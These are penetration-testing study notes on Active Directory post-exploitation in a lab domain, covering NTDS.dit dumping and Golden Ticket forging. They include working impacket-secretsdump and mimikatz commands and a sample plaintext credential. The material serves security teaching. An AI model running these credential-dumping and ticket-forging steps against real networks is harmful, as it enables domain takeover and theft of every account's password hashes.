# Introduction
A structured approach followed after obtaining domain-level control to assess the extent of compromise, identify privileged accounts, extract credentials, and evaluate access to domain resources. Common activities include Kerberos ticket attacks, credential dumping, lateral movement, persistence assessment, and identifying paths to additional systems.

**WE OWN THE DOMAIN NOW WHAT?**
- Provide as much value to the client as possible.
	- Put your blinders on and do it again.    
	- Dump the NTDS.dit and crack passwords.    
	- Enumerate shares for sensitive information.    
- Persistence can be important.
	- What happens if our DA access is lost?    
	- Creating a DA account can be useful (**DO NOT FORGET TO DELETE IT LATER**).    
	- Creating a Golden Ticket can be useful, too.    

- Do a little dance, probably.

# Dumping the NTDS.dit
Extracting the **NTDS.dit** database from a Domain Controller after obtaining domain-level privileges. It contains **Active Directory account information**, **including password hashes**, which can be extracted and analyzed offline using tools like **secretsdump.py** for credential recovery and further domain assessment.

**Note:** Accessing or copying NTDS.dit may trigger EDR, file-access monitoring, and SIEM alerts, potentially notifying the defensive team.

Hands-on:
1. run `impacket-secretsdump ECORP.local/phillip:'PP@DA2022'@192.168.122.75 -just-dc-ntlm`
> This dumps out the Secrets in NTDS.dit

# Golden Ticket Attacks
Golden Ticket attacks involve forging **Kerberos Ticket Granting Tickets (TGTs)** using the NTLM hash of the domain's **KRBTGT account**, allowing an attacker to impersonate domain users and potentially obtain persistent, highly privileged access to the Active Directory domain.

**Note:** Golden Ticket activity may trigger Kerberos anomaly detection, suspicious ticket-lifetime alerts, and SIEM investigations.

**What is it?**
- When we compromise the `krbtgt account` , we own the domain
- We can request access to any resource or system on the domain
- Golden Tickets == Complete access to every machine

Hands-on:
1. Transfer `mimikatz` to Domain Controller Machine
2. run : `mimikatz.exe`
3. set `privilege::debug`
4. run : `lsadump::lsa /inject /name:krbtgt`
   store : Domain SID & NTLMv1 Hash

![Domain SID and NTLM hash](Assets/Domain%20SID%20and%20NTLM%20hash.png)

5. Generate the Golden Ticket... and pass it with Pass-The-Ticket
   run : `kerberos::golden /User:Administrator /domain:ECORP.local /sid: <domain-sid> /krbtgt:<ntlm-hash> /id:500 /ptt`
6. run : `misc::cmd` 
   this pops up a new command prompt
7. And that's it... You own the Domain
   Now you can play around with it... 
   (try playing around with `PsExec.exe` and `Silver Tickets`)
> For Example:
> `dir \\ElliotA\c$` - list the content present in c drive or c$ share
> `ElliotA` - it is the PC name
   

